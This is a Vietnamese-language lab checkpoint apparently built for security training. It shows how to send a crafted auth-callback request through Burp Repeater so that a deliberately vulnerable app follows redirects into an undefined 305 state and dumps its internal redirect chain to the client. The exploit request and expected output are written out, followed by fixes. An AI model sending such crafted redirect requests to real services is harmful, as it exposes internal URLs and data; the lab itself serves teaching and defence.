# CP4 - Kich Hoat Diagnostic State Bang Burp Suite

## Muc Tieu

Tim redirect status lam app roi vao `errorState`.

Trong insecure mode, victim dung transition table cho mot so redirect status quen thuoc. Khi gap status khong co trong table, app gan:

```text
reason = undefined redirect transition
```

Loi co chu y trong lab: sau khi bat `errorState`, app van tiep tuc follow redirect.

## Target Da Chuan Bi

Final target hop le:

```text
http://redirect-server:5000/redir?manifest=1
```

Base64url:

```text
aHR0cDovL3JlZGlyZWN0LXNlcnZlcjo1MDAwL3JlZGlyP21hbmlmZXN0PTE
```

`stopAt=7` tao chuoi redirect di qua status khong duoc transition table dinh nghia.

## Thuc Hien Tren Burp

Dan request sau vao Repeater va bam Send:

```http
GET /auth/callback?return_url=http%3A%2F%2Fredirect-server%3A5000%2Fredir%3Fto%3DaHR0cDovL3JlZGlyZWN0LXNlcnZlcjo1MDAwL3JlZGlyP21hbmlmZXN0PTE%26stopAt%3D7 HTTP/1.1
Host: localhost:5003
Connection: close

```

## Ket Qua Mong Doi

Response la diagnostic report:

```json
{
  "ok": false,
  "error": "upstream diagnostic report",
  "capturedAtHop": 3,
  "reason": "undefined redirect transition",
  "chain": []
}
```

Trong `chain` se thay status `305`:

```json
{
  "hop": 3,
  "statusCode": 305
}
```

Trong Burp, co the dung tab Search cua response de tim:

```text
"statusCode":305
undefined redirect transition
```

## Y Nghia

Day la loi trung tam cua lab:

```text
305 khong nam trong transition table
  -> app bat errorState
  -> app van follow cac Location tiep theo
  -> error handler dump raw chain ve client
```

Defense can sua dung nguyen nhan:

```text
Gap transition khong dinh nghia thi dung ngay.
Khong follow tiep.
Khong dump raw chain/body/header/internal URL ve client.
```
